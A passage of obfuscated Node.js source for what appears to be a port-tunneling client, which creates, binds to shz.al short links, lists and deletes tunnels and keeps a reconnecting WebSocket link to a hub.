                'UxOTQ': m9(0x81),
                'ORUaQ': m9(0x6bd),
                'BEhDt': function (u, v) {
                    return u + v;
                },
                'ooekw': m9(0x53b)
            }, g = d && d[m9(0x104a)] || f[m9(0x6fb)], h = !!(d && d[m9(0x632)]), i = d && d[m9(0x409)] !== undefined && d[m9(0x409)] !== null ? d[m9(0x409)] : null, j = d && f[m9(0x756)](d[m9(0xa40)], undefined) && f[m9(0x880)](d[m9(0xa40)], null) ? d[m9(0xa40)] : null, k = h || f[m9(0x3d5)](i, null) || j !== null;
        if (k) {
            const u = f[m9(0x1153)](a0d0, a, i, j);
            if (u) {
                const v = new Error(u);
                v[m9(0xe84)] = 0x190, v[m9(0xcec)] = a;
                throw v;
            }
            for (const w of this['tunnels'][m9(0x57b)]()) {
                for (const x of w) {
                    if (x[m9(0xcec)] === a && f[m9(0x3d5)](x[m9(0x409)], null)) {
                        const y = new Error(m9(0xc35)[m9(0x10da)](a, '\x20already\x20has\x20a\x20bound\x20tunnel\x20(')[m9(0x10da)](x[m9(0x409)], m9(0xebf)));
                        y[m9(0xe84)] = 0x199, y[m9(0xcec)] = a;
                        throw y;
                    }
                }
            }
        }
        const l = this['tunnels']['get'](a) || [];
        if (f['wimQx'](l[m9(0x77b)], 0x0) && !b) {
            const z = new Error(m9(0x1ac)[m9(0x10da)](a, m9(0x432)));
            z['status'] = 0x199, z[m9(0xcec)] = a;
            throw z;
        }
        let m, n, o, p, q = null;
        try {
            [m, n, o, p] = await (this[m9(0x85f)] || a0by)(f[m9(0x953)]);
        } catch (A) {
            if (g !== f['MpviG']) {
                const B = new Error(f[m9(0x596)](f[m9(0x484)], A[m9(0x163)]));
                B[m9(0xe84)] = 0x1f4, B[m9(0xcec)] = a;
                throw B;
            }
            q = A;
        }
        const r = f[m9(0xd61)](q, null), s = r ? m[m9(0x1071)](f[m9(0x12c)]) ? m : f['NrYAi'](f[m9(0x12c)], m) : null, t = {
                'tunnelDomain': s,
                'port': a,
                'createdAt': r ? new Date()[m9(0x82f)]()['replace'](/\.\d{3}Z$/, 'Z') : null,
                'transport': c ? f[m9(0xdf3)] : 'h2',
                'quicFailures': 0x0,
                'consecutiveFailures': r ? 0x0 : 0x1,
                'status': r ? f[m9(0xec1)] : f[m9(0x45f)],
                'lastError': r ? null : f[m9(0x369)](a0cN, q && q[m9(0x163)] ? q[m9(0x163)] : q),
                'lastErrorAt': r ? null : f[m9(0x816)](a0cO),
                'lastRegisteredAt': r ? new Date()[m9(0x82f)]()['replace'](/\.\d{3}Z$/, 'Z') : null,
                'source': g,
                'shzName': null,
                'shzKey': null,
                'shzKeyExplicit': ![],
                'onDomainChange': null,
                'stopped': ![],
                'sock': null,
                'conn': null,
                'runPromise': null
            };
        t['runPromise'] = this[m9(0x631)](t, n, o, p)[m9(0x3e6)](C => {
            const ma = m9;
            this['log']['warning'](f[ma(0xe48)](f[ma(0xb53)](f[ma(0xb53)](f[ma(0x850)], s), f['OBEXp']), C['message'])), !t[ma(0x68a)] && (t[ma(0xe84)] = f[ma(0x45f)], t['lastError'] = f[ma(0x111f)](a0cN, C && C[ma(0x163)] ? C[ma(0x163)] : C), t['lastErrorAt'] = a0cO());
        }), l[m9(0x685)](t), this[m9(0xc62)][m9(0xaca)](a, l);
        if (k && r) {
            const C = i !== null ? String(i) : a0cY(a), D = f[m9(0xeb1)](j, null) ? f[m9(0x111f)](String, j) : f[m9(0x15c)](a0cZ, C);
            this['_applyBind'](t, C, D, j !== null), this[m9(0x3c7)](), this[m9(0x558)](t);
        }
        return r ? this['log'][m9(0xc59)](f[m9(0xe48)](f[m9(0x518)](f['kfARd'](f[m9(0x61d)], s), f[m9(0xe71)]) + a, '\x20(') + t[m9(0x8b0)] + ')') : this[m9(0x340)][m9(0x113d)](f['BEhDt'](f[m9(0x9a9)](f[m9(0xe48)](f['wfrmk'](m9(0x88e), a) + '\x20(', t[m9(0x8b0)]), f['ooekw']), q && q[m9(0x163)] ? q[m9(0x163)] : q)), t;
    }
    ['_applyBind'](a, b, c, d = ![]) {
        const mb = a0dc;
        a[mb(0x409)] = b, a[mb(0xa40)] = c, a[mb(0x266)] = d, a[mb(0x100e)] = (f, g) => {
            const mc = mb;
            a0cW[mc(0x8a7)](g, b, c);
        };
    }
    [a0dc(0x558)](a) {
        const md = a0dc;
        a0cW['reportDomainChange'](a[md(0xdf4)], a['shzName'], a[md(0xa40)])['catch'](() => {
        });
    }
    [a0dc(0x3c7)]() {
        const me = a0dc, a = {
                'ytJlW': function (c, d) {
                    return c !== d;
                }
            }, b = [];
        for (const c of this[me(0xc62)][me(0x57b)]()) {
            for (const d of c) {
                if (a[me(0x572)](d[me(0x409)], null)) {
                    const f = {
                        'port': d[me(0xcec)],
                        'name': d[me(0x409)]
                    };
                    if (d['shzKey'] !== null && d[me(0x266)])
                        f['key'] = d[me(0xa40)];
                    b[me(0x685)](f);
                }
            }
        }
        return a0aZ['saveArgobinds'](b);
    }
    [a0dc(0xbd2)](a, b, c) {
        const mf = a0dc, d = {
                'BDAXF': function (g, h) {
                    return g !== h;
                },
                'lLMBh': function (g, h) {
                    return g === h;
                },
                'lMeWn': function (g, h) {
                    return g > h;
                }
            }, f = this[mf(0xc62)][mf(0x951)](a) || [];
        if (f['length'] === 0x0)
            return {
                'status': 0x194,
                'message': mf(0xbe4)[mf(0x10da)](a)
            };
        if (d[mf(0xae2)](b, undefined) && d[mf(0xae2)](b, null) && d[mf(0xae2)](b, '')) {
            const g = f[mf(0x111e)](h => h['tunnelDomain'] === b);
            if (d['lLMBh'](g[mf(0x77b)], 0x0))
                return {
                    'status': 0x194,
                    'message': mf(0xbe4)[mf(0x10da)](a, '\x20with\x20domain\x20')['concat'](b)
                };
            return {
                'status': 'ok',
                'entry': g[0x0]
            };
        }
        if (d[mf(0x71a)](f[mf(0x77b)], 0x1))
            return {
                'status': 0x199,
                'message': 'multiple\x20tunnels\x20exist\x20on\x20port\x20'[mf(0x10da)](a, mf(0xa79))
            };
        return {
            'status': 'ok',
            'entry': f[0x0]
        };
    }
    async [a0dc(0xfd1)](a, b, c = null, d = null) {
        const mg = a0dc, f = {
                'NUPCS': mg(0xfd1),
                'mkwRw': function (l, m) {
                    return l === m;
                },
                'FbcWB': mg(0xa3e),
                'jDLkx': function (l, m) {
                    return l !== m;
                },
                'hOjub': function (l, m) {
                    return l !== m;
                },
                'vIlCV': function (l, m) {
                    return l(m);
                },
                'rqgRZ': function (l, m) {
                    return l(m);
                },
                'ucoYx': function (l, m) {
                    return l !== m;
                },
                'tvMWO': function (l, m) {
                    return l + m;
                },
                'IJWBC': 'https://shz.al/~'
            }, g = a0d0(a, c, d);
        if (g)
            return {
                'status': 0x190,
                'message': g
            };
        const h = this[mg(0xbd2)](a, b, f['NUPCS']);
        if (h[mg(0xe84)] !== 'ok')
            return h;
        const i = h[mg(0x213)];
        if (f[mg(0x5e5)](i['source'], f[mg(0x142)]))
            return {
                'status': 0x199,
                'message': 'tunnel\x20on\x20port\x20'[mg(0x10da)](a, mg(0xc6d))
            };
        for (const l of this['tunnels'][mg(0x57b)]()) {
            for (const m of l) {
                if (f[mg(0x4fa)](m, i) && m['port'] === a && m[mg(0x409)] !== null)
                    return {
                        'status': 0x199,
                        'message': mg(0xc35)['concat'](a, mg(0xb09))[mg(0x10da)](m[mg(0x409)], mg(0xebf))
                    };
            }
        }
        const j = f[mg(0xc32)](c, null) ? f['vIlCV'](String, c) : f[mg(0x62a)](a0cY, a), k = f[mg(0xba8)](d, null) ? String(d) : f[mg(0x5bc)](a0cZ, j);
        return this[mg(0x263)](i, j, k, f['hOjub'](d, null)), this['_persistArgobinds'](), this[mg(0x558)](i), {
            'status': 'ok',
            'bound': !![],
            'port': a,
            'tunnel_domain': i[mg(0xdf4)],
            'shz_name': j,
            'shz_url': f[mg(0x2e8)](f[mg(0xb94)], j)
        };
    }
    async ['unbind'](a, b) {
        const mh = a0dc, c = {
                'FvRSF': function (i, j) {
                    return i !== j;
                }
            }, d = this[mh(0xbd2)](a, b, mh(0xf81));
        if (c['FvRSF'](d[mh(0xe84)], 'ok'))
            return d;
        const f = d[mh(0x213)];
        if (f[mh(0x409)] === null)
            return {
                'status': 0x194,
                'message': mh(0x589)[mh(0x10da)](a, '\x20has\x20no\x20shz.al\x20binding')
            };
        const g = f[mh(0x409)], h = f['shzKey'];
        return f[mh(0x409)] = null, f['shzKey'] = null, f[mh(0x266)] = ![], f[mh(0x100e)] = null, this[mh(0x3c7)](), a0cW[mh(0xf4c)](g, h)['catch'](() => {
        }), {
            'status': 'ok',
            'bound': ![],
            'port': a,
            'tunnel_domain': f['tunnelDomain'],
            'shz_name': null,
            'shz_url': null
        };
    }
    [a0dc(0x64b)]() {
        const mi = a0dc, a = {
                'bOrjl': function (d, f) {
                    return d === f;
                },
                'HGqrD': mi(0x97d),
                'rXnyD': function (d, f) {
                    return d + f;
                }
            }, b = [], c = [...this[mi(0xc62)][mi(0xbfb)]()][mi(0xc7d)]((d, f) => d - f);
        for (const d of c) {
            for (const f of this[mi(0xc62)][mi(0x951)](d)) {
                if (a[mi(0xd6a)](f[mi(0xdf4)], null))
                    continue;
                b['push']({
                    'tunnel_domain': f[mi(0xdf4)],
                    'port': f[mi(0xcec)],
                    'created_at': f['createdAt'],
                    'transport': f[mi(0x8b0)],
                    'status': f[mi(0xe84)] || a[mi(0xe1)],
                    'last_error': f[mi(0x9ce)] ?? null,
                    'last_error_at': f[mi(0xb28)] ?? null,
                    'consecutive_failures': f[mi(0x1a0)] || 0x0,
                    'last_registered_at': f[mi(0x7e0)] ?? null,
                    'shz_name': f['shzName'] ?? null,
                    'shz_url': f[mi(0x409)] ? a['rXnyD'](mi(0x1100), f[mi(0x409)]) : null
                });
            }
        }
        return b;
    }
    async [a0dc(0xcc8)](a, b) {
        const mj = a0dc, c = {
                'oioWo': function (j, k) {
                    return j === k;
                },
                'QDlRr': function (j, k) {
                    return j > k;
                },
                'jQTPi': function (j, k) {
                    return j !== k;
                },
                'Bgtfa': mj(0xc6c),
                'nuoFQ': function (j, k) {
                    return j !== k;
                },
                'DoHSR': mj(0x97d),
                'EMWDE': function (j, k) {
                    return j + k;
                },
                'ltVAa': mj(0x1100),
                'jKopD': function (j, k) {
                    return j > k;
                },
                'KVzSF': function (j, k) {
                    return j + k;
                },
                'oYiMQ': mj(0xca4)
            }, d = this[mj(0xc62)][mj(0x951)](a) || [];
        if (c[mj(0xd6)](d[mj(0x77b)], 0x0))
            return {
                'status': 0x194,
                'message': mj(0xbe4)[mj(0x10da)](a)
            };
        let f;
        if (c['oioWo'](b, undefined) || b === null || c['oioWo'](b, '')) {
            if (c[mj(0xc7a)](d[mj(0x77b)], 0x1))
                return {
                    'status': 0x199,
                    'message': 'multiple\x20tunnels\x20exist\x20on\x20port\x20'[mj(0x10da)](a, mj(0xa79))
                };
            f = d;
        } else {
            f = d[mj(0x111e)](j => j[mj(0xdf4)] === b);
            if (f[mj(0x77b)] === 0x0)
                return {
                    'status': 0x194,
                    'message': mj(0xbe4)[mj(0x10da)](a, mj(0x3d3))['concat'](b)
                };
        }
        const g = [], h = [];
        for (const j of f) {
            j[mj(0x68a)] = !![];
            if (c[mj(0xb7)](j['conn'], null))
                try {
                    j[mj(0x6ec)]['close'](c[mj(0x8da)]);
                } catch (l) {
                }
            if (j['sock'] !== null)
                try {
                    j[mj(0x612)][mj(0x1df)]();
                } catch (m) {
                }
            await j[mj(0xb0)]['catch'](() => {
            });
            const k = j[mj(0x409)];
            c[mj(0xfa8)](j[mj(0x409)], null) && (h[mj(0x685)]([
                j['shzName'],
                j[mj(0xa40)]
            ]), j[mj(0x409)] = null, j[mj(0xa40)] = null, j['shzKeyExplicit'] = ![]), g['push']({
                'tunnel_domain': j[mj(0xdf4)],
                'port': j[mj(0xcec)],
                'created_at': j[mj(0x1f8)],
                'transport': j[mj(0x8b0)],
                'status': j['status'] || c[mj(0x725)],
                'last_error': j[mj(0x9ce)] ?? null,
                'last_error_at': j['lastErrorAt'] ?? null,
                'consecutive_failures': j[mj(0x1a0)] || 0x0,
                'last_registered_at': j[mj(0x7e0)] ?? null,
                'shz_name': k,
                'shz_url': k ? c[mj(0x8c4)](c['ltVAa'], k) : null
            });
        }
        const i = d['filter'](n => !n[mj(0x68a)]);
        c[mj(0xc44)](i[mj(0x77b)], 0x0) ? this[mj(0xc62)][mj(0xaca)](a, i) : this[mj(0xc62)][mj(0x7b1)](a);
        if (h[mj(0x77b)] > 0x0) {
            this['_persistArgobinds']();
            for (const [n, o] of h) {
                a0cW['deleteShzal'](n, o)[mj(0x3e6)](() => {
                });
            }
        }
        for (const p of g) {
            this[mj(0x340)][mj(0xc59)](c[mj(0x758)](c[mj(0xb6d)], p[mj(0xc63)]));
        }
        return {
            'status': 'ok',
            'deleted': g[mj(0x77b)],
            'tunnels': g
        };
    }
    async [a0dc(0x631)](a, b, c, d) {
        const mk = a0dc, f = {
                'ltNci': function (k, l) {
                    return k < l;
                },
                'KLugw': function (k, l) {
                    return k + l;
                },
                'PiTHz': mk(0xf6c),
                'MzrUX': function (k, l) {
                    return k === l;
                },
                'XTDgV': function (k, l) {
                    return k > l;
                },
                'mkgTc': function (k, l) {
                    return k(l);
                },
                'AKPaE': function (k, l) {
                    return k * l;
                },
                'vKtDp': mk(0x97d),
                'CAgmG': function (k) {
                    return k();
                },
                'TbVkn': function (k, l) {
                    return k !== l;
                },
                'pgZRe': mk(0xc60),
                'KqQdj': function (k, l) {
                    return k == l;
                },
                'RmmGz': function (k, l) {
                    return k !== l;
                },
                'xVywH': mk(0x4de),
                'hAVXf': mk(0xba0),
                'FKbaD': function (k, l) {
                    return k > l;
                },
                'BaboN': mk(0xc6c),
                'NPPvW': function (k, l) {
                    return k % l;
                },
                'NcHnm': function (k, l) {
                    return k % l;
                },
                'RyBCg': function (k, l) {
                    return k + l;
                },
                'xCcjF': mk(0xa9),
                'gPRxA': mk(0xebe),
                'BbmZy': function (k, l) {
                    return k(l);
                },
                'Wmime': function (k, l) {
                    return k !== l;
                },
                'TreQL': mk(0x956),
                'Eqoqa': mk(0xd54),
                'Irgxw': function (k, l) {
                    return k === l;
                },
                'pQikB': function (k, l) {
                    return k >= l;
                },
                'IiVZj': function (k) {
                    return k();
                },
                'sGNWl': mk(0x7e8),
                'gkDYv': function (k, l) {
                    return k * l;
                },
                'dniOB': function (k, l) {
                    return k(l);
                }
            }, g = f[mk(0xccf)](f[mk(0x5ed)], a[mk(0xcec)]), h = async k => {
                const ml = mk;
                for (let l = 0x0; f[ml(0xb08)](l, k) && !a['stopped']; l += 0x1f4) {
                    await new Promise(m => setTimeout(m, Math[ml(0x640)](0x1f4, k - l)));
                }
            };
        let i = b === null || f[mk(0xa6b)](b, undefined);
        if (!i)
            a[mk(0x1a0)] = 0x0;
        let j = 0x0;
        while (!a[mk(0x68a)]) {
            if (i) {
                if (f[mk(0x100b)](a['consecutiveFailures'], 0x0))
                    await f[mk(0xae4)](h, f[mk(0x2cb)](a0cM(a[mk(0x1a0)]), 0x3e8));
                if (a[mk(0x68a)])
                    break;
                if (await this['_reregister'](a, (o, p, q) => {
                        b = o, c = p, d = q;
                    }))
                    i = ![], a[mk(0x1a0)] = 0x0, a[mk(0x6d9)] = 0x0, a['status'] = f[mk(0x75b)], a[mk(0x9ce)] = null, a[mk(0xb28)] = null, a['lastRegisteredAt'] = f['CAgmG'](a0cO);
                else {
                    a['consecutiveFailures'] += 0x1;
                    f['TbVkn'](a[mk(0xe84)], f[mk(0x8b9)]) && (a[mk(0xe84)] = f[mk(0x8b9)], f[mk(0xfc8)](a[mk(0x9ce)], null) && (a['lastError'] = mk(0x92c), a['lastErrorAt'] = f[mk(0x260)](a0cO)));
                    continue;
                }
            }
            let k = null, l = null, m = null;
            try {
                const o = f[mk(0x72e)](f['mkgTc'](String, process.env.KISAMA_EDGE_INSECURE || '')[mk(0x9f4)](), f['xVywH']);
                if (f['MzrUX'](a['transport'], f['hAVXf'])) {
                    m = await a0cF(this[mk(0x340)], f[mk(0x6e4)](a0cP, 0x0) ? a0cP : 0x7530, o);
                    if (a['stopped']) {
                        try {
                            m['close'](f[mk(0xf38)]);
                        } catch (p) {
                        }
                        break;
                    }
                    a[mk(0x6ec)] = m, j = f[mk(0x9f2)](f[mk(0xccf)](j, 0x1), 0x4), await new a0cE(m, g, b, c, d, j, this['log'])[mk(0x644)]();
                } else {
                    k = await this[mk(0xb57)](o, this['log']);
                    if (a[mk(0x68a)]) {
                        try {
                            k[mk(0x1df)]();
                        } catch (q) {
                        }
                        break;
                    }
                    a[mk(0x612)] = k, j = f[mk(0x156)](j + 0x1, 0x4), l = new this[(mk(0x615))](k, g, b, c, d, j, this[mk(0x340)], a['tunnelDomain'], ![], { 'printed': !![] }), await l['run']();
                }
            } catch (r) {
                if (!a[mk(0x68a)]) {
                    this['log'][mk(0x113d)](f[mk(0x4da)](f[mk(0xccf)](f[mk(0x1002)], a[mk(0xdf4)]), mk(0x4f5)) + r[mk(0x163)]);
                    if (f[mk(0x4f6)](a['status'], f[mk(0x8b9)]))
                        a[mk(0xe84)] = f[mk(0xd37)];
                    a[mk(0x9ce)] = f[mk(0x477)](a0cN, r && r[mk(0x163)] ? r['message'] : r), a[mk(0xb28)] = f[mk(0x260)](a0cO);
                }
            } finally {
                if (k !== null)
                    try {
                        k['destroy']();
                    } catch (s) {
                    }
                if (f[mk(0x9c)](m, null))
                    try {
                        m[mk(0x23b)](f['TreQL']);
                    } catch (t) {
                    }
                a[mk(0x612)] = null, a['conn'] = null;
            }
            if (a[mk(0x68a)])
                break;
            const n = f[mk(0x72e)](l, null) && l[mk(0xf19)] || m !== null && m[mk(0xf19)];
            if (n) {
                const u = f[mk(0x2ab)][mk(0x136)]('|');
                let v = 0x0;
                while (!![]) {
                    switch (u[v++]) {
                    case '0':
                        a['lastErrorAt'] = null;
                        continue;
                    case '1':
                        a[mk(0x6d9)] = 0x0;
                        continue;
                    case '2':
                        a[mk(0x7e0)] = f[mk(0x260)](a0cO);
                        continue;
                    case '3':
                        a[mk(0x9ce)] = null;
                        continue;
                    case '4':
                        a[mk(0xe84)] = mk(0x97d);
                        continue;
                    case '5':
                        a[mk(0x1a0)] = 0x0;
                        continue;
                    }
                    break;
                }
            } else {
                a[mk(0x1a0)] += 0x1;
                if (a[mk(0xe84)] !== mk(0xc60))
                    a[mk(0xe84)] = f['gPRxA'];
                f[mk(0x331)](a[mk(0x8b0)], f['hAVXf']) && (a[mk(0x6d9)] += 0x1, f[mk(0xdcb)](a[mk(0x6d9)], a0cI) && (a['transport'] = 'h2', this[mk(0x340)]['warning'](mk(0xa9)['concat'](a['tunnelDomain'], mk(0x1018))['concat'](a[mk(0x6d9)], mk(0x716))), a[mk(0x6d9)] = 0x0)), f['pQikB'](a[mk(0x1a0)], a0cI) && (await this['_reregister'](a, (w, x, y) => {
                    b = w, c = x, d = y;
                }) ? (a[mk(0x1a0)] = 0x0, a[mk(0x6d9)] = 0x0, a['status'] = mk(0x97d), a[mk(0x9ce)] = null, a[mk(0xb28)] = null, a[mk(0x7e0)] = f['IiVZj'](a0cO)) : (f[mk(0x72e)](a['status'], f[mk(0x8b9)]) && (a['status'] = mk(0xc60), f['KqQdj'](a[mk(0x9ce)], null) && (a[mk(0x9ce)] = f['sGNWl'], a[mk(0xb28)] = a0cO())), await h(f[mk(0x519)](a0cM(a['consecutiveFailures']), 0x3e8))));
            }
            !a[mk(0x68a)] && await h((f['FKbaD'](a[mk(0x1a0)], 0x0) ? f[mk(0xac3)](a0cM, a['consecutiveFailures']) : a0cG) * 0x3e8);
        }
    }
    ['_reregister'](a, b) {
        const mm = a0dc, c = {
                'CDUSQ': function (f, g, h, i) {
                    return f(g, h, i);
                },
                'qpGLT': 'https://',
                'NunyB': function (f, g) {
                    return f + g;
                },
                'JkTJZ': function (f, g) {
                    return f === g;
                },
                'NLSrV': function (f, g) {
                    return f == g;
                },
                'LKHdr': function (f) {
                    return f();
                },
                'DtDZX': function (f, g) {
                    return f + g;
                },
                'HVrCx': mm(0xfb7),
                'NWLCX': function (f, g) {
                    return f + g;
                },
                'XNjJd': function (f, g) {
                    return f + g;
                },
                'gqJQQ': mm(0x6ef),
                'QrvGk': mm(0xcd1),
                'eEkod': mm(0x9a1),
                'ZqbYl': function (f, g, h) {
                    return f(g, h);
                },
                'DODxQ': mm(0x7aa),
                'CCxrd': mm(0x8f3),
                'Acynn': mm(0x10ef),
                'GCeXM': function (f, g) {
                    return f(g);
                }
            }, d = this[mm(0x85f)] || a0by;
        return c[mm(0x550)](d, mm(0x217))[mm(0x4ca)](([f, g, h, i]) => {
            const mn = mm, j = a[mn(0xdf4)];
            c[mn(0xdd3)](b, g, h, i), a['tunnelDomain'] = f[mn(0x1071)](c[mn(0xf50)]) ? f : c['NunyB'](c[mn(0xf50)], f);
            if (c[mn(0x106e)](j, null)) {
                if (c[mn(0xa0d)](a[mn(0x1f8)], null))
                    a['createdAt'] = c[mn(0x96a)](a0cO);
                this[mn(0x340)][mn(0x113d)](c[mn(0xa1f)](c[mn(0x866)], a[mn(0xdf4)]));
            } else
                this[mn(0x340)]['warning'](c[mn(0x1005)](c['XNjJd'](c['gqJQQ'] + j, c[mn(0x442)]), a[mn(0xdf4)]));
            const k = c[mn(0x106e)](typeof a['onDomainChange'], c[mn(0xc76)]) ? a[mn(0x100e)] : this[mn(0x100e)];
            if (typeof k === mn(0x9a1))
                try {
                    c[mn(0xc5f)](k, j, a['tunnelDomain']);
                } catch (l) {
                }
            return !![];
        })['catch'](f => {
            const mo = mm;
            return this[mo(0x340)][mo(0x113d)](c['NunyB'](c[mo(0x134)](c[mo(0x134)](mo(0xa9), a[mo(0xdf4)] === null ? c[mo(0xa51)] : c[mo(0x591)]), c[mo(0xcc3)]), f[mo(0x163)])), ![];
        });
    }
}
const a0cS = require('ws');
class a0cT {
    constructor(a, b, c, d, f, g = 'startup', h = '') {
        const mp = a0dc, i = {
                'qhmJU': function (l, m) {
                    return l(m);
                },
                'qNqKx': function (l, m) {
                    return l || m;
                },
                'CeqtN': function (l, m, n) {
                    return l(m, n);
                },
                'FdGmV': function (l, m) {
                    return l(m);
                },
                'xNNEn': 'reconnecting',
                'Zfelj': function (l, m) {
                    return l * m;
                }
            };
        this[mp(0xb52)] = i[mp(0x9ca)](a0az, a), this[mp(0x9c2)] = i['qNqKx'](b, '')[mp(0xa4d)]()['toLowerCase'](), this[mp(0xcec)] = i[mp(0x25a)](parseInt, c, 0xa), this['ports'] = Array[mp(0xb1a)](d) ? [...d] : i[mp(0x9ca)](a0a7, d), this[mp(0x104a)] = g, this[mp(0x340)] = f || a0S;
        const j = a0aa(a0aH[mp(0x920)]);
        j ? (this['log']['warn'](mp(0xde0)[mp(0x10da)](j, mp(0x18b))), this[mp(0x7d5)] = null) : this[mp(0x7d5)] = (a0aH['KHUB_PUBLIC_URL'] || '')['trim']()[mp(0xe3b)](/\/+$/, '') || null;
        const k = i[mp(0x9b0)](a0ac, h);
        k ? (this['log'][mp(0xd20)](mp(0xddc)[mp(0x10da)](k, '\x20(源值\x20')[mp(0x10da)](JSON[mp(0xe5f)](h), '),\x20回退根组上报')), this[mp(0xde3)] = '') : this[mp(0xde3)] = i[mp(0xe61)](h, '')['trim']()['toLowerCase'](), this[mp(0xee)] = i[mp(0x9ca)](a0ay, this['hubUrl']) ? null : this[mp(0xb52)], this[mp(0xf53)] = ''[mp(0x10da)](this['publicUrl'] || this['resolvedHubUrl'] || this[mp(0xb52)], '/')[mp(0x10da)](this['kname']), this[mp(0xe84)] = i['xNNEn'], this['lastError'] = null, this[mp(0xb28)] = null, this[mp(0x1a0)] = 0x0, this[mp(0x1125)] = null, this[mp(0x749)] = 0x0, this[mp(0x186)] = null, this[mp(0x6ab)] = Math[mp(0xab7)](0x5, a0aH['KISAMA_HUB_PING_INTERVAL']) * 0x3e8, this[mp(0xb88)] = Math[mp(0xab7)](0.5, a0aH[mp(0x3e8)]), this[mp(0x541)] = Math[mp(0xab7)](this[mp(0xb88)], a0aH['KISAMA_HUB_RETRY_MAX_SECONDS']), this[mp(0xb81)] = i[mp(0x5c4)](Math['max'](0x5, a0aH[mp(0x148)]), 0x3e8), this['_maxBody'] = Math[mp(0xab7)](0x1, a0aH['KISAMA_HUB_MAX_BODY']), this[mp(0x10ca)] = null, this[mp(0x149)] = null, this[mp(0x83e)] = ![], this[mp(0xe9)] = null, this['_loopPromise'] = null;
    }
    [a0dc(0x647)]() {
        const mq = a0dc;
        return {
            'tunnel_status': this['status'],
            'source': this[mq(0x104a)],
            'hub': this[mq(0xb52)],
            'resolved_hub': this[mq(0xee)],
            'kname': this[mq(0x9c2)],
            'url': this[mq(0xf53)],
            'public_url': this['publicUrl'] || this['resolvedHubUrl'] || this['hubUrl'],
            'group': this[mq(0xde3)],
            'ports': [...this[mq(0xbdf)]][mq(0xc7d)]((c, d) => c - d),
            'consecutive_failures': this[mq(0x1a0)],
            'last_error': this[mq(0x9ce)],
            'last_error_at': this[mq(0xb28)],
            'last_connected_at': this[mq(0x1125)],
            'relay_count': this[mq(0x749)]
        };
    }
    [a0dc(0x4a4)](a = 0x3a98) {
        const mr = a0dc, b = {
                'UGOGL': mr(0x97d),
                'aRZEL': mr(0x760),
                'QyxFI': function (d, f, g) {
                    return d(f, g);
                },
                'QdXxA': function (d, f) {
                    return d + f;
                }
            }, c = b[mr(0x10e6)](Date[mr(0x50d)](), Math[mr(0xab7)](0x3e8, a));
        return new Promise(d => {
            const ms = mr, f = {
                    'wlGHH': function (h, i) {
                        return h(i);
                    },
                    'NGUBW': function (h, i) {
                        return h(i);
                    },
                    'Fzfwm': b[ms(0xff5)],
                    'NItnJ': function (h, i) {
                        return h >= i;
                    },
                    'SXwCa': b[ms(0xc18)]
                }, g = b['QyxFI'](setInterval, () => {
                    const mt = ms;
                    if (this['_stopFlag'])
                        return clearInterval(g), f[mt(0xb26)](d, {
                            'ok': ![],
                            'err': new Error(mt(0xf9))
                        });
                    if (this['_registerError'])
                        return f[mt(0x87f)](clearInterval, g), f[mt(0xb26)](d, {
                            'ok': ![],
                            'err': this[mt(0x186)]
                        });
                    if (this[mt(0xe84)] === f['Fzfwm'])
                        return f[mt(0x87f)](clearInterval, g), f[mt(0xb26)](d, {
                            'ok': !![],
                            'err': null
                        });
                    if (f[mt(0xbcf)](Date['now'](), c))
                        return clearInterval(g), f[mt(0xb26)](d, {
                            'ok': ![],
                            'err': new Error(f[mt(0x10b1)])
                        });
                }, 0xc8);
        });
    }
    [a0dc(0x1110)](a) {
        const mu = a0dc, b = {
                'wDWjt': mu(0xebe),
                'yoymx': function (c) {
                    return c();
                }
            };
        this[mu(0x1a0)] += 0x1, this[mu(0xe84)] = b[mu(0xbc4)], this[mu(0x9ce)] = String(a && a[mu(0x163)] || a)[mu(0xb3a)](0x0, 0x12c), this[mu(0xb28)] = b[mu(0x1133)](a0aF);
    }
    [a0dc(0xd63)]() {
        const mv = a0dc, a = {
                'ZFOLF': function (b, c, d, f) {
                    return b(c, d, f);
                }
            };
        return a['ZFOLF'](a0aE, this[mv(0x1a0)], this[mv(0xb88)], this[mv(0x541)]);
    }
    ['start']() {
        const mw = a0dc;
        if (this[mw(0xe7d)])
            return;
        this[mw(0x83e)] = ![], this[mw(0xe7d)] = this[mw(0x19a)]()[mw(0x3e6)](() => {
        });
    }
    [a0dc(0xc46)]() {
        const mx = a0dc, a = { 'nAtRQ': mx(0x6a9) };
        this[mx(0x83e)] = !![];
        if (this[mx(0xe9)]) {
            try {
                this[mx(0xe9)][mx(0x23b)](0x3e8, a[mx(0x187)]);
            } catch (b) {
            }
            this[mx(0xe9)] = null;
        }
    }
    [a0dc(0x3cf)](a) {
        const my = a0dc, b = {
                'mRDlA': function (d, f) {
                    return d === f;
                }
            }, c = this[my(0xe9)];
        if (c && b['mRDlA'](c['readyState'], a0cS[my(0x888)]))
            try {
                c[my(0x6a5)](JSON[my(0xe5f)](a));
            } catch (d) {
            }
    }
    async [a0dc(0x19a)]() {
        const mz = a0dc, a = {
                'JvqWY': function (b, c) {
                    return b instanceof c;
                },
                'auuto': function (b, c) {
                    return b * c;
                }
            };
        while (!this['_stopFlag']) {
            try {
                await this['_connectOnce']();
            } catch (c) {
                this[mz(0x1110)](c), this[mz(0x186)] = a['JvqWY'](c, a0aG) ? c : null;
            }
            if (this[mz(0x83e)])
                break;
            const b = this[mz(0xd63)]();
            this[mz(0x340)][mz(0x113d)](mz(0x560)[mz(0x10da)](this[mz(0x9ce)], mz(0x1a4))['concat'](Math[mz(0x1013)](b), mz(0x51f))[mz(0x10da)](this['consecutiveFailures'], mz(0x4a0))), await this['_sleepInterruptible'](a[mz(0x4dd)](b, 0x3e8));
        }
    }
    [a0dc(0x102d)](a) {
        const b = {
            'IuYrD': function (c, d) {
                return c - d;
            },
            'nAPyx': function (c, d) {
                return c(d);
            },
            'IOdPE': function (c, d, f) {
                return c(d, f);
            }
        };
        return new Promise(c => {
            const mB = a0b, d = {
                    'Jdnyi': function (h, i) {
                        return h >= i;
                    },
                    'VmCAL': function (h, i) {
                        return b['IuYrD'](h, i);
                    },
                    'GgBxV': function (h, i) {
                        const mA = a0b;
                        return b[mA(0xbed)](h, i);
                    }
                }, f = Date['now'](), g = b[mB(0xd06)](setInterval, () => {
                    const mC = mB;
                    (this[mC(0x83e)] || d[mC(0x828)](d[mC(0x408)](Date[mC(0x50d)](), f), a)) && (d[mC(0x5d5)](clearInterval, g), c());
                }, 0xfa);
        });
    }
    async ['_connectOnce']() {
        const mD = a0dc, a = {
                'eVFWk': function (d) {
                    return d();
                },
                'YHjWo': function (d, f) {
                    return d(f);
                },
                'AApBU': function (d) {
                    return d();
                },
